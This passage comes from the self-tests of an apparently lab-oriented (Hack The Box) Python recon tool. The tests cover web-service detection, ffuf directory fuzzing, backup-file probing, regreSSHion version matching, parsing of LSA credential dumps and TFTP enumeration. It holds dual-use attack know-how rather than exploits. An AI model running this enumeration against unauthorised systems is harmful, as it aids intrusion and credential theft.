    assert not is_web(fake(name="wsman", port=5985))     # WinRM no se fuzzea como web
    assert not is_web(fake(name="http", port=47001))     # 47001 = listener HTTP de WinRM
    assert not is_web(fake(name="http", product="Microsoft HTTPAPI httpd", port=8080))  # HTTP.sys, no web real
    # BUG (visto en vivo, puerto 8443 de un HTB real): un .NET/HttpListener REAL sobre HTTP.sys
    # comparte el mismo banner Microsoft-HTTPAPI/2.0 que WinRM, pero SÍ tiene rutas propias
    # (login a medida) — el redirect Location:/el CORS/el título propio lo delatan; is_web()
    # debe tratarlo como web, no descartarlo entero (antes la Fase 6/7 nunca lo tocaba).
    assert is_web(fake(name="http", product="Microsoft HTTPAPI httpd", port=8443,
                       **{"http-headers": "Location: /login\r\nAccess-Control-Allow-Origin: *",
                          "http-title": "Did not follow redirect to /login"}))
    assert is_web(fake(name="http", product="Microsoft HTTPAPI httpd", port=8443,
                       **{"http-headers": "Access-Control-Allow-Origin: *"}))  # CORS solo, sin Location: también cuenta
    assert is_web(fake(name="http", product="Microsoft HTTPAPI httpd", port=8443,
                       **{"http-title": "Nexion DocReader"}))                  # título propio (no 'Not Found') también cuenta
    # BUG (mismo HTB real, mismo puerto 8443): -sV confirmó HTTP EN CLARO ('name' == 'http'), pero
    # web_scheme() forzaba 'https' por el nº de puerto (443/8443) sin mirar lo que -sV YA sabía —
    # mandaba un ClientHello TLS a un servidor que solo habla texto plano (el propio
    # ssl-ccs-injection: timeout de ese mismo run es la prueba de que NO hay TLS ahí). Toda la
    # pipeline web (whatweb/katana/nuclei/nikto/ffuf) apuntaba a https://…:8443/ y fallaba.
    assert web_scheme(fake(name="http", port=8443)) == "http"      # -sV manda sobre el puerto
    assert web_scheme(fake(name="http", port=443)) == "http"       # mismo caso en 443
    assert web_scheme(fake(name="https", port=8443)) == "https"    # -sV SÍ confirmó TLS: respeta
    assert web_scheme(fake(name="http", port=8443, tunnel="ssl")) == "https"   # tunnel=ssl manda también
    assert web_scheme(fake(name="unknown", port=8443)) == "https"  # sin señal de -sV → conjetura por puerto (igual que antes)
    assert web_scheme(fake(name="unknown", port=8080)) == "http"   # puerto no convencional sin señal → http por defecto
    assert is_web(fake(name="http", port=8080))
    assert is_web(fake(name="unknown", port=3000))       # puerto web típico (dev server) sin fingerprint de nmap → web
    assert not is_web(fake(name="unknown", port=2222))   # puerto no web desconocido → NO se fuzzea
    # http-proxy (nmap lo pone a un 8080 sin identificar): web SOLO si el sondeo HEAD / obtuvo HTTP/
    assert is_web(fake(name="http-proxy", port=8080, banner="HTTP/1.1 200 OK"))
    assert not is_web(fake(name="http-proxy", port=8080, banner=""))
    assert not is_web(fake(name="http-proxy", port=8080, banner=None))
    # ...y el sondeo de banner SÍ manda el HEAD a un http-proxy (si no, ese banner nunca llegaría)
    _gb_seen = []
    _gb_orig = globals()["grab_banner"]
    globals()["grab_banner"] = lambda ip, port, timeout=3.0, web=False, source_port=None: (
        _gb_seen.append((port, web)) or ("HTTP/1.1 200 OK" if web else ""))
    try:
        _gb_p = [dict(fake(name="http-proxy", port=8080, banner=""), ip="10.0.0.1"),
                 dict(fake(name="ssh", port=22, banner=""), ip="10.0.0.1")]
        import contextlib as _cl_gb
        import io as _io_gb
        with _cl_gb.redirect_stdout(_io_gb.StringIO()):
            grab_all_banners(_gb_p)
    finally:
        globals()["grab_banner"] = _gb_orig
    assert sorted(_gb_seen) == [(22, False), (8080, True)], _gb_seen
    assert is_web(_gb_p[0]) and not is_web(_gb_p[1])
    # catch-all que refleja la ruta (tamaños dispersos): con una masa enorme se colapsa igual
    _ca_big = [{"path": f"p{i}", "status": 200, "length": 500 + i} for i in range(1200)]
    _ca_out = _collapse_catchall_hits(_ca_big)
    assert len(_ca_out) <= 7 and any(h.get("catchall") for h in _ca_out), len(_ca_out)
    assert _detect_cms("http://x [200 OK] PoweredBy[WordPress]") == "wordpress"
    # #7: bajo TUNNEL, ffuf baja la concurrencia (-t 8, no -t 40) para no saturar el pivot ni
    # devolver resultados parciales como completos.
    _real_run_ff, _real_tunnel_ff, _ff_cmd = globals()["_run_ffuf_stream"], TUNNEL, {}
    def _cap_run(cmd, timeout=None, outfile=None, on_rec=None, **kw):
        _ff_cmd["cmd"] = cmd
        return 0, []
    globals()["_run_ffuf_stream"], globals()["TUNNEL"] = _cap_run, True
    try:
        run_ffuf("http://x/FUZZ", "/tmp/wl", "/tmp/out.json", "http", [])
    finally:
        globals()["_run_ffuf_stream"], globals()["TUNNEL"] = _real_run_ff, _real_tunnel_ff
    assert _ff_cmd["cmd"][_ff_cmd["cmd"].index("-t") + 1] == "8", _ff_cmd["cmd"]
    assert "40" not in _ff_cmd["cmd"], _ff_cmd["cmd"]
    # --resume: ffuf reutiliza el .json de un run anterior para el MISMO puerto/wordlist — antes
    # era lo ÚNICO de --resume que SIEMPRE se relanzaba entero, aunque nada hubiera cambiado
    # (reportado en vivo: hasta 600s por wordlist tirados). Mismo criterio que los XML de nmap.
    assert _parse_ffuf_json('{"results": [{"input": {"FUZZ": "admin"}, "status": 200, "length": 10}]}') == \
        [{"input": {"FUZZ": "admin"}, "status": 200, "length": 10}]
    assert _parse_ffuf_json("no es json") is None
    assert _parse_ffuf_json('{"sin_results": true}') is None
    _fd_dir = Path(tempfile.mkdtemp())
    _fd_wl = _fd_dir / "miwordlist.txt"
    _fd_wl.write_text("admin\n")
    _fd_cached = _fd_dir / "ffuf_80_root_miwordlist.json"
    _fd_cached.write_text(json.dumps({"results": [{"input": {"FUZZ": "admin"}, "status": 200, "length": 123}]}))
    _ffuf_mark(_fd_cached, False, 5, 600)               # v2.32.0: solo se reutiliza una lista MARCADA completa
    _real_run_ffuf, _rf_calls = run_ffuf, []
    globals()["run_ffuf"] = lambda *a, **kw: (_rf_calls.append(a), [])[1]
    globals()["RESUME"] = True
    try:
        _fd_hits = fuzz_dirs("10.0.0.1", {"port": 80, "tunnel": "", "name": "http"}, [str(_fd_wl)], None, _fd_dir)
    finally:
        globals()["run_ffuf"], globals()["RESUME"] = _real_run_ffuf, False
    assert _rf_calls == []                              # NO relanza ffuf: reutiliza el .json
    assert _fd_hits == [{"path": "admin", "status": 200, "length": 123}]
    # fichero corrupto/truncado → SÍ relanza (nunca se queda sin datos por un .json a medias)
    _fd_cached.write_text("{ json roto")
    globals()["run_ffuf"] = lambda *a, **kw: (_rf_calls.append(a), [{"input": {"FUZZ": "x"}, "status": 200, "length": 1}])[1]
    globals()["RESUME"] = True
    try:
        _fd_hits2 = fuzz_dirs("10.0.0.1", {"port": 80, "tunnel": "", "name": "http"}, [str(_fd_wl)], None, _fd_dir)
    finally:
        globals()["run_ffuf"], globals()["RESUME"] = _real_run_ffuf, False
    assert len(_rf_calls) == 1                           # SÍ relanzó ffuf
    assert _fd_hits2 == [{"path": "x", "status": 200, "length": 1}]
    # sin --resume (normal): ffuf se relanza aunque el .json ya exista
    _rf_calls.clear()
    _fd_cached.write_text(json.dumps({"results": [{"input": {"FUZZ": "admin"}, "status": 200, "length": 123}]}))
    globals()["run_ffuf"] = lambda *a, **kw: (_rf_calls.append(a), [])[1]
    globals()["RESUME"] = False
    try:
        fuzz_dirs("10.0.0.1", {"port": 80, "tunnel": "", "name": "http"}, [str(_fd_wl)], None, _fd_dir)
    finally:
        globals()["run_ffuf"] = _real_run_ffuf
    assert len(_rf_calls) == 1

    # --resume: la clave de la caché incluye hostname y extensiones. Antes 'ffuf_80_root_<lista>.json'
    # valía para la IP, para el hostname y para cualquier --ext: reutilizaba rutas de OTRA configuración.
    _fd_cached.write_text(json.dumps({"results": [{"input": {"FUZZ": "admin"}, "status": 200, "length": 123}]}))
    _rf_calls.clear()
    globals()["run_ffuf"] = lambda *a, **kw: (_rf_calls.append(a), [])[1]
    globals()["RESUME"] = True
    try:
        fuzz_dirs("10.0.0.1", {"port": 80, "tunnel": "", "name": "http"}, [str(_fd_wl)], None, _fd_dir,
                  hostname="box.htb")                     # otro host → NO reutiliza el .json de la IP
        assert len(_rf_calls) == 1, _rf_calls
        fuzz_dirs("10.0.0.1", {"port": 80, "tunnel": "", "name": "http"}, [str(_fd_wl)], ".php,.txt", _fd_dir)
        assert len(_rf_calls) == 2, _rf_calls             # otra --ext → tampoco
        fuzz_dirs("10.0.0.1", {"port": 80, "tunnel": "", "name": "http"}, [str(_fd_wl)], None, _fd_dir)
        assert len(_rf_calls) == 2, _rf_calls             # misma config que el .json cacheado → SÍ lo reutiliza
    finally:
        globals()["run_ffuf"], globals()["RESUME"] = _real_run_ffuf, False

    # ── v2.32.0: marcadores '.done', --resume honesto, presupuesto y orden de wordlists ─────────
    # (1) ffuf real: -maxtime corta con rc=0 y deja un JSON VÁLIDO → solo el tiempo delata el corte.
    assert _ffuf_was_cut(3.7, 3) and _ffuf_was_cut(600.2, 600) and _ffuf_was_cut(2.6, 3)
    assert not _ffuf_was_cut(12.3, 600) and not _ffuf_was_cut(0.4, 600)
    assert _ffuf_limits() == (40, 600) and _ffuf_limits(stealth=True) == (5, 1800)
    globals()["TUNNEL"] = True
    try:
        assert _ffuf_limits() == (8, 1200) and _ffuf_budget() == 3600
    finally:
        globals()["TUNNEL"] = False
    assert _ffuf_budget() == 1800 and _ffuf_budget(stealth=True) == 5400
    globals()["FUZZ_BUDGET_S"] = 600
    try:
        assert _ffuf_budget() == 600
        globals()["FUZZ_BUDGET_S"] = 5
        assert _ffuf_budget() == 60                       # suelo de 1 min: nunca un presupuesto absurdo
    finally:
        globals()["FUZZ_BUDGET_S"] = None
    # (2) marcador: ida y vuelta; ausente/ilegible → None (= incompleta, nunca "completa por defecto")
    _mk = _fd_dir / "ffuf_mark_test.json"
    assert _ffuf_state(_mk) is None
    _ffuf_mark(_mk, False, 12.34, 600)
    assert _ffuf_state(_mk) == "complete"
    _ffuf_mark(_mk, True, 600.9, 600)
    assert _ffuf_state(_mk) == "partial"
    _ffuf_done_path(_mk).write_text("{ roto")
    assert _ffuf_state(_mk) is None
    _ffuf_done_path(_mk).write_text("[1,2]")
    assert _ffuf_state(_mk) is None
    # (3) fuzz_dirs: tras un ffuf que terminó SOLO (rc 0) se escribe el marcador según el tiempo;
    #     sin rc (Ctrl-C/kill/ffuf ausente) NO se escribe.
    _fp_port = {"port": 81, "tunnel": "", "name": "http"}
    _fp_out = _fd_dir / "ffuf_81_root_miwordlist.json"
    _fp_hit = [{"input": {"FUZZ": "x"}, "status": 200, "length": 1,
                "url": "http://10.0.0.1:81/x"}]

    def _fake_ffuf(rc, elapsed, maxtime):
        def _f(url, wl, outfile, scheme, extra, **kw):
            Path(outfile).write_text(json.dumps({"results": _fp_hit}))
            kw["info"].update(rc=rc, elapsed=elapsed, maxtime=maxtime) if rc is not None else None
            return _fp_hit
        return _f
    for _rc, _el, _want in ((0, 40.0, "complete"), (0, 600.3, "partial"), (None, 0.0, None)):
        for _x in (_fp_out, _ffuf_done_path(_fp_out)):
            if _x.exists():
                _x.unlink()
        _pl = []
        globals()["run_ffuf"] = _fake_ffuf(_rc, _el, 600)
        _real_hg_mk, globals()["_http_get"] = _http_get, lambda *a, **k: (200, {}, "")   # GET de control: vivo
        try:
            fuzz_dirs("10.0.0.1", _fp_port, [str(_fd_wl)], None, _fd_dir, partial=_pl)
        finally:
            globals()["run_ffuf"], globals()["_http_get"] = _real_run_ffuf, _real_hg_mk
        assert _ffuf_state(_fp_out) == _want, (_rc, _el, _ffuf_state(_fp_out))
        assert bool(_pl) == (_want == "partial"), _pl
    # (3b) L1: ffuf sale rc=0 tras un Ctrl-C (el hilo no ve la excepción) pero _FUZZ_STOP ya está
    #      activo → NO se escribe marcador 'complete'.
    for _x in (_fp_out, _ffuf_done_path(_fp_out)):
        if _x.exists():
            _x.unlink()

    def _fake_ffuf_ctrlc(url, wl, outfile, scheme, extra, **kw):
        Path(outfile).write_text(json.dumps({"results": _fp_hit}))
        kw["info"].update(rc=0, elapsed=4.0, maxtime=600)
        _FUZZ_STOP.set()
        return _fp_hit
    globals()["run_ffuf"] = _fake_ffuf_ctrlc
    try:
        fuzz_dirs("10.0.0.1", _fp_port, [str(_fd_wl)], None, _fd_dir)
    finally:
        globals()["run_ffuf"] = _real_run_ffuf
        _FUZZ_STOP.clear()
    assert _ffuf_state(_fp_out) is None, _ffuf_state(_fp_out)
    # (4) --resume: sin marcador (Ctrl-C / run antiguo) → RELANZA; 'complete' → reutiliza en silencio;
    #     'partial' → reutiliza PERO lo anota como cobertura parcial (relanzarla la volvería a cortar).
    for _state, _expect_calls, _expect_partial in ((None, 1, False), ("complete", 0, False), ("partial", 0, True)):
        _fp_out.write_text(json.dumps({"results": _fp_hit}))
        if _ffuf_done_path(_fp_out).exists():
            _ffuf_done_path(_fp_out).unlink()
        if _state:
            _ffuf_mark(_fp_out, _state == "partial", 5, 600)
        _rf_calls.clear()
        _pl = []
        globals()["run_ffuf"] = lambda *a, **kw: (_rf_calls.append(a), _fp_hit)[1]
        globals()["RESUME"] = True
        try:
            fuzz_dirs("10.0.0.1", _fp_port, [str(_fd_wl)], None, _fd_dir, partial=_pl)
        finally:
            globals()["run_ffuf"], globals()["RESUME"] = _real_run_ffuf, False
        assert len(_rf_calls) == _expect_calls, (_state, len(_rf_calls))
        assert bool(_pl) == _expect_partial, (_state, _pl)
    # (5) presupuesto: con 60 s y un ffuf que "tarda" 50 s, la 2ª lista aún cabe (queda 10 s <20 → se
    #     omite) — se comprueba con un reloj falso, sin esperar nada. La omisión queda anotada.
    _clock = [1000.0]
    _real_mono = time.monotonic
    time.monotonic = lambda: _clock[0]
    _wl2, _wl3 = _fd_dir / "lista2.txt", _fd_dir / "lista3.txt"
    _wl2.write_text("a\n")
    _wl3.write_text("b\n")
    _seen_maxtime = []

    def _slow_ffuf(url, wl, outfile, scheme, extra, **kw):
        _seen_maxtime.append(kw.get("maxtime"))
        _clock[0] += 50
        return []
    globals()["run_ffuf"] = _slow_ffuf
    globals()["FUZZ_BUDGET_S"] = 60
    _pl = []
    try:
        fuzz_dirs("10.0.0.1", {"port": 82, "tunnel": "", "name": "http"}, [str(_fd_wl), str(_wl2), str(_wl3)],
                  None, _fd_dir, partial=_pl)
    finally:
        time.monotonic = _real_mono
        globals()["run_ffuf"], globals()["FUZZ_BUDGET_S"] = _real_run_ffuf, None
    assert _seen_maxtime == [60], _seen_maxtime          # solo la 1ª lista corre; recibe el tope = el presupuesto
    assert len(_pl) == 2 and all("sin presupuesto" in x for x in _pl), _pl
    # (6) el informe lo dice: cobertura PARCIAL sale como 'media' aunque no haya hits
    _pf = _ffuf_hit_findings(80, [], partial=["big.txt (cortada a los 600 s)"])
    assert len(_pf) == 1 and _pf[0][0] == "media" and "cobertura PARCIAL" in _pf[0][1] and "big.txt" in _pf[0][1]
    _pf2 = _ffuf_hit_findings(80, [{"path": "retro", "status": 301, "length": 154}], partial=["big.txt (omitida: sin presupuesto)"])
    assert [s for s, _t in _pf2] == ["media", "info"]
    assert _ffuf_hit_findings(80, [], partial=[]) == [] and _ffuf_hit_findings(80, [], partial=None) == []
    assert _FuzzLive().partial == []
    # (7) orden de las wordlists por defecto: de pequeña a grande; -w respeta el orden del operador.
    _real_wp, _real_always = dict(WORDLIST_PROFILES), WORDLIST_ALWAYS
    _wbig, _wmid, _wsmall = _fd_dir / "big.txt", _fd_dir / "mid.txt", _fd_dir / "small.txt"
    _wbig.write_text("x\n" * 5000)
    _wmid.write_text("x\n" * 500)
    _wsmall.write_text("x\n" * 5)
    WORDLIST_PROFILES["big"] = [str(_wbig), str(_wmid)]   # el perfil 'big' real empieza por la MÁS grande
    globals()["WORDLIST_ALWAYS"] = str(_wsmall)
    try:
        assert pick_wordlists(None, "big") == [str(_wsmall), str(_wmid), str(_wbig)]
        assert pick_wordlists(None, "big", add_always=False) == [str(_wmid), str(_wbig)]
        assert pick_wordlists([str(_wbig), str(_wsmall)], "big") == [str(_wbig), str(_wsmall)]   # orden del operador
    finally:
        WORDLIST_PROFILES.clear()
        WORDLIST_PROFILES.update(_real_wp)
        globals()["WORDLIST_ALWAYS"] = _real_always
    assert _wordlist_weight("/no/existe/de/verdad.txt") == 0
    # (8) v2.32.0: la carpeta del objetivo se cierra a 0700 (los informes llevan credenciales en claro);
    #     no toca la carpeta padre y no revienta si falta alguna subcarpeta.
    _hd_parent = Path(tempfile.mkdtemp())
    os.chmod(_hd_parent, 0o755)
    _hd = _hd_parent / "10.0.0.9"
    (_hd / "nmap").mkdir(parents=True)
    (_hd / "web").mkdir()
    for _d in (_hd, _hd / "nmap", _hd / "web"):
        os.chmod(_d, 0o755)
    (_hd / "report.html").write_text("pass: hunter2")
    _harden_results_dir(_hd)
    assert all(((_d.stat().st_mode & 0o777) == 0o700) for _d in (_hd, _hd / "nmap", _hd / "web"))
    assert (_hd_parent.stat().st_mode & 0o777) == 0o755          # el padre (~/htb) NO se toca
    _harden_results_dir(_hd_parent / "no-existe")                # sin carpeta: no lanza
    shutil.rmtree(_hd_parent, ignore_errors=True)
    # (9) v2.32.0: _dbg — un fallo tragado deja rastro en commands.log SIEMPRE, y a pantalla solo con
    #     --verbose; nunca lanza (ni con un commands.log inescribible ni con una excepción rara).
    import contextlib
    import io as _io_dbg
    _dbg_log = Path(tempfile.mkdtemp()) / "commands.log"
    _set_commands_log(_dbg_log)
    _real_verbose = VERBOSE
    _buf_dbg = _io_dbg.StringIO()
    try:
        globals()["VERBOSE"] = False
        with contextlib.redirect_stdout(_buf_dbg):
            _dbg("no pude borrar un temporal", OSError(13, "Permission denied", "/tmp/x.pw"))
        assert _buf_dbg.getvalue() == ""                          # sin -v: nada en pantalla
        _logged = _dbg_log.read_text()
        assert "[dbg] no pude borrar un temporal" in _logged and "PermissionError" in _logged and "/tmp/x.pw" in _logged, _logged
        globals()["VERBOSE"] = True
        with contextlib.redirect_stdout(_buf_dbg):
            _dbg("sonda opcional falló")
        assert "[dbg] sonda opcional falló" in _buf_dbg.getvalue()   # con -v sí; sin excepción no añade '—'
        assert " — " not in _buf_dbg.getvalue().split("[dbg]")[-1]
        _set_commands_log(Path("/no/existe/de/verdad/commands.log"))
        _dbg("log inescribible", ValueError("x"))                 # no lanza
        _set_commands_log(None)
        _dbg("sin log", KeyError("k"))                            # tampoco
    finally:
        globals()["VERBOSE"] = _real_verbose
        _set_commands_log(None)

    # -recursion (operator-asked: "comprueba que hace ffuf también a los subdirectorios que
    # encuentra") — se pasa '-recursion -recursion-depth 3' salvo en --stealth (ahí el
    # objetivo es pasar desapercibido, no generar más tráfico).
    _rf_calls.clear()
    globals()["run_ffuf"] = lambda url, wl, outfile, scheme, extra, **kw: (_rf_calls.append(extra), [])[1]
    globals()["RESUME"] = False
    try:
        fuzz_dirs("10.0.0.1", {"port": 80, "tunnel": "", "name": "http"}, [str(_fd_wl)], None, _fd_dir)
        fuzz_dirs("10.0.0.1", {"port": 80, "tunnel": "", "name": "http"}, [str(_fd_wl)], None, _fd_dir, stealth=True)
    finally:
        globals()["run_ffuf"] = _real_run_ffuf
    assert "-recursion" in _rf_calls[0] and "-recursion-depth" in _rf_calls[0], _rf_calls[0]
    assert "-recursion" not in _rf_calls[1], _rf_calls[1]   # --stealth: sin recursión

    # BUG real corregido al implementar -recursion: un hit DENTRO de una subcarpeta recursada
    # solo trae el nombre PELADO en 'input.FUZZ' (p. ej. 'flag.txt'), sin el 'sub/' delante —
    # confirmado montando un servidor de prueba real con -recursion de verdad. 'url' SÍ es la
    # ruta completa; el path mostrado se deriva de ahí, nunca de 'input.FUZZ', para no perder
    # en qué subcarpeta estaba.
    globals()["run_ffuf"] = lambda *a, **kw: [
        {"input": {"FUZZ": "index.html"}, "url": "http://10.0.0.1:80/index.html", "status": 200, "length": 10},
        {"input": {"FUZZ": "flag.txt"}, "url": "http://10.0.0.1:80/sub/flag.txt", "status": 200, "length": 5},
    ]
    try:
        _fd_rec = fuzz_dirs("10.0.0.1", {"port": 80, "tunnel": "", "name": "http"}, [str(_fd_wl)], None, _fd_dir)
    finally:
        globals()["run_ffuf"] = _real_run_ffuf
    assert {"path": "index.html", "status": 200, "length": 10} in _fd_rec
    assert {"path": "sub/flag.txt", "status": 200, "length": 5} in _fd_rec, _fd_rec

    # _ffuf_hit_findings: antes los hits de ffuf solo rellenaban la tabla pasiva de 'Fuzzing
    # web/vhosts' (sin severidad, invisible en Quick Wins/Hallazgos accionables) — caso real:
    # ffuf encontró '/retro' (la única ruta no trivial de todo el sitio) y no se destacaba en
    # ningún sitio por el que se empieza a mirar. Ahora sale como hallazgo 'info' (+'media' si
    # alguna ruta tiene pinta sensible).
    assert _ffuf_hit_findings(80, []) == []
    _ffh = _ffuf_hit_findings(80, [{"path": "retro", "status": 301, "length": 154}])
    assert _ffh == [("info", "ffuf 80: 1 ruta(s)/fichero(s) descubiertos por diccionario — /retro (301)")]
    _ffh2 = _ffuf_hit_findings(80, [
        {"path": "images", "status": 200, "length": 500},
        {"path": "admin", "status": 200, "length": 300},
        {"path": ".git/HEAD", "status": 200, "length": 23},
    ])
    assert _ffh2[0][0] == "info" and "3 ruta(s)/fichero(s)" in _ffh2[0][1]
    assert _ffh2[1] == ("media", "ffuf 80: 2 ruta(s) con pinta interesante — /admin, /.git/HEAD")
    # Barrido de copias de respaldo: SOLO para ficheros dinámicos hallados (no para rutas/directorios),
    # acotado, con el base_url real y las extensiones de respaldo.
    _bkhits = [{"path": "login.php", "status": 200, "length": 1200},
               {"path": "images", "status": 200, "length": 10}]
    _ffbk = _ffuf_hit_findings(80, _bkhits)
    _bk = next((t for s, t in _ffbk if "copias de respaldo" in t), None)
    assert _bk and "1 fichero(s) dinámico(s)" in _bk and "login.php" in _bk, _ffbk
    assert "curl" not in _bk and "for f in" not in _bk, _bk   # el comando no va en el texto del hallazgo
    _bkc = _ffuf_backup_cmd(80, _bkhits, "http://web.htb:80/")
    assert ".bak" in _bkc and ".swp" in _bkc and 'http://web.htb:80/"$f$e"' in _bkc and " '~' " in _bkc, _bkc
    assert "images" not in _bkc and "images" not in _bk   # un directorio no es un fichero dinámico
    _bkr = {"findings": list(_ffbk), "next": ["otro paso"]}
    _set_ffuf_backup_step(_bkr, 80, _bkhits, "http://web.htb:80/")
    _set_ffuf_backup_step(_bkr, 80, _bkhits + [{"path": "a.php"}], "http://web.htb:80/")
    assert len(_bkr["next"]) == 2 and "a.php" in _bkr["next"][1] and list(_bkr["_cmd_for"]) == [_bk], _bkr
    # --port amplio compactado en rangos
    assert _ports_arg([443, 80, 8000, 8001, 8002, 81]) == "80,81,443,8000-8002"
    assert _ports_arg(range(1, 65536)) == "1-65535"
    # Revisión de distro con el parche → no es candidato; sin parche o sin distro → sí
    def _rg(b):
        return [h["name"] for h in _banner_cves(b) if h["name"] == "openssh-regresshion"]

    assert not _rg("OpenSSH 8.9p1 Ubuntu 3ubuntu0.10") and not _rg("SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5")
    assert not _rg("OpenSSH 9.2p1 Debian 2+deb12u3")
    assert _rg("OpenSSH 8.9p1 Ubuntu 3ubuntu0.6") and _rg("OpenSSH 9.2p1 Debian 2") and _rg("OpenSSH 9.3")
    # LSA: etiquetas con forma de cuenta sí; líneas sueltas no
    _lsal = _parse_nxc_lsa("\n".join("SMB 10.0.0.1 445 DC01 " + x for x in (
        "(Unknown User):Summer2024!", "NT AUTHORITY\\LocalService:Pa55w0rd", "CORP\\svc backup:Welcome1",
        " | Question: nombre de tu mascota", " | --> Answer: Fluffy", "- Version : 1",
        "0000   41 3A 42                                          A:B")))["creds"]
    assert [u for u, _p in _lsal] == ["(Unknown User)", "NT AUTHORITY\\LocalService", "CORP\\svc backup"], _lsal
    assert [_lsa_loginable(u) for u, _p in _lsal] == [False, False, True]
    _ctl = _control_path(".git/HEAD")
    assert _ctl.startswith(".pz") and _ctl.endswith("/HEAD") and _control_path("web.config").endswith(".config")
    assert _ZK_REPLY_RE.search("Zookeeper version: 3.4.6") and not _ZK_REPLY_RE.search("HTTP/1.1 400 Bad Request")
    assert not any("copias de respaldo" in t for s, t in _ffuf_hit_findings(80, [{"path": "docs", "status": 200, "length": 5}]))

    # #23: catch-all collapse. Un server que devuelve el MISMO status (500 el típico) a casi
    # cualquier ruta dejaba decenas de miles de filas de ruido en web_hits/findings.json/informe
    # (caso real: 163 897 rutas '500' idénticas → findings.json de 15 MB). _collapse_catchall_hits
    # colapsa ese status dominante a una sola fila-resumen, conservando los hits reales de otros
    # status y una muestra de los de longitud atípica.
    _cc_small = [{"path": f"p{i}", "status": 500, "length": 9} for i in range(10)]
    assert _collapse_catchall_hits(_cc_small) is _cc_small            # bajo min_count → intacto
    _cc_noise = ([{"path": f"n{i}", "status": 500, "length": 9} for i in range(95)]
                 + [{"path": f"real{i}", "status": 200, "length": 100 + i} for i in range(5)])
    _cc_out = _collapse_catchall_hits(_cc_noise)
    assert len(_cc_out) == 6, _cc_out                                # 5 reales (200) + 1 resumen
    assert sum(1 for h in _cc_out if h["status"] == 200) == 5        # los 200 reales intactos
    _cc_sum = [h for h in _cc_out if h.get("catchall")]
    assert len(_cc_sum) == 1 and _cc_sum[0]["catchall"] == 95 and _cc_sum[0]["status"] == 500
    assert "catch-all" in _cc_sum[0]["path"]
    # longitud ATÍPICA dentro del status dominante → se conserva como muestra (posible error real)
    _cc_aty = ([{"path": f"n{i}", "status": 500, "length": 9} for i in range(90)]
               + [{"path": "weird", "status": 500, "length": 4242}]
               + [{"path": "ok", "status": 200, "length": 100}])
    _cc_aty_out = _collapse_catchall_hits(_cc_aty)
    assert any(h.get("length") == 4242 and h["status"] == 500 for h in _cc_aty_out), _cc_aty_out
    assert [h for h in _cc_aty_out if h.get("catchall")][0]["catchall"] == 90  # 91 masa − 1 atípico
    # status dominante en nº absoluto pero NO en fracción (~50/50) → no se toca
    _cc_even = ([{"path": f"a{i}", "status": 200, "length": i} for i in range(50)]
                + [{"path": f"b{i}", "status": 403, "length": i} for i in range(50)])
    assert _collapse_catchall_hits(_cc_even) is _cc_even             # 50/100 < 90% → intacto

    # un sitio real con status dominante pero tamaños DISTINTOS no es un catch-all: no se colapsa
    _cc_site = ([{"path": f"page{i}", "status": 200, "length": 1000 + i} for i in range(45)]
                + [{"path": f"dir{i}/", "status": 301, "length": 0} for i in range(3)])
    assert _collapse_catchall_hits(_cc_site) is _cc_site
    # _FuzzLive: el tope anti-runaway descarta el ruido del catch-all, NO los hits reales posteriores
    _real_lhm = globals()["_LIVE_HITS_MAX"]
    globals()["_LIVE_HITS_MAX"] = 50
    try:
        _fl = _FuzzLive()
        for _i in range(50):
            _fl.add({"path": f"n{_i}", "status": 500, "length": 9})
        assert not _fl.add({"path": "n_extra", "status": 500, "length": 9}) and _fl.dropped == 1
        _fl.merge([{"path": "admin", "status": 200, "length": 77}, {"path": "backup.zip", "status": 200, "length": 5}])
        assert {"admin", "backup.zip"} <= {h["path"] for h in _fl.snapshot()}, _fl.snapshot()
    finally:
        globals()["_LIVE_HITS_MAX"] = _real_lhm

    # detección de IIS para el mini-recon web
    assert _is_iis(fake(product="Microsoft IIS httpd", version="10.0"))
    assert _is_iis(fake(name="http", **{"http-headers": "X-Powered-By: ASP.NET"}))
    assert _is_iis(fake(name="http", **{"http-headers": "X-AspNet-Version: 4.0.30319"}))
    assert not _is_iis(fake(product="Apache httpd"))
    assert not _is_iis(fake(product="Microsoft HTTPAPI httpd", version="2.0"))  # HTTPAPI NO es IIS
    nse = _nse_for(ports, host, ("smb", "nbstat"))
    assert any("smb-enum-shares" in lbl for lbl, _ in nse)

    # tftp-enum: TFTP no tiene listado de directorio, así que sin nombre conocido no había nada
    # que leer a ciegas — el NSE tftp-enum resuelve justo eso probando una lista de nombres
    # comunes, y antes nadie lo lanzaba (el barrido UDP genérico va deliberadamente sin --script).
    # Formato real documentado en el propio script (nmap/scripts/tftp-enum.nse, @output).
    assert _parse_tftp_enum(
        "PORT   STATE SERVICE REASON\n69/udp open  tftp    script-set\n"
        "| tftp-enum:\n|   bootrom.ld\n|_  pxelinux.0\n"
    ) == ["bootrom.ld", "pxelinux.0"]
    assert _parse_tftp_enum("69/udp open  tftp    script-set\n") == []   # sin bloque tftp-enum
    assert _parse_tftp_enum("") == []
    _real_rc_tftp = run_capture
    _tftp_cmds = []

    def _fake_tftp_rc(cmd, timeout=None, quiet=False, **kw):
        _tftp_cmds.append(cmd)
        return 0, "| tftp-enum:\n|   bootrom.ld\n|_  pxelinux.0\n"

    globals()["run_capture"] = _fake_tftp_rc
    try:
        _tftp_fp = fp_tftp("10.0.0.1", [{"port": 69, "state": "open"}], [], {}, False)
    finally:
        globals()["run_capture"] = _real_rc_tftp
    assert _tftp_cmds == [["nmap", "-sU", "-Pn", "-n", "-p", "69", "--script", "tftp-enum", "10.0.0.1"]]
    assert any(s == "alta" and "bootrom.ld" in t and "pxelinux.0" in t for s, t in _tftp_fp["findings"])
    assert "tftp 10.0.0.1 -c get bootrom.ld" in _tftp_fp["next"]
    assert "tftp 10.0.0.1 -c get pxelinux.0" in _tftp_fp["next"]
    # sin ningún fichero encontrado → sin hallazgo, sugerencia manual (no afirma nada que no sepa)
    globals()["run_capture"] = lambda cmd, timeout=None, quiet=False, **kw: (0, "69/udp open  tftp    script-set\n")
    try:
        _tftp_fp2 = fp_tftp("10.0.0.1", [{"port": 69, "state": "open"}], [], {}, False)
    finally:
        globals()["run_capture"] = _real_rc_tftp
    assert _tftp_fp2["findings"] == []
    assert any("tftp-enum no encontró nada" in n for n in _tftp_fp2["next"])

    # Nuevos protocolos + motor de credenciales por defecto (Fase 5c), sin tocar la red
    assert classify(fake(name="postgresql", port=5432)) == "postgres"
    assert classify(fake(name="", port=5432)) == "postgres"
    assert classify(fake(name="mongodb", port=27017)) == "mongodb"
    assert classify(fake(name="", port=27017)) == "mongodb"
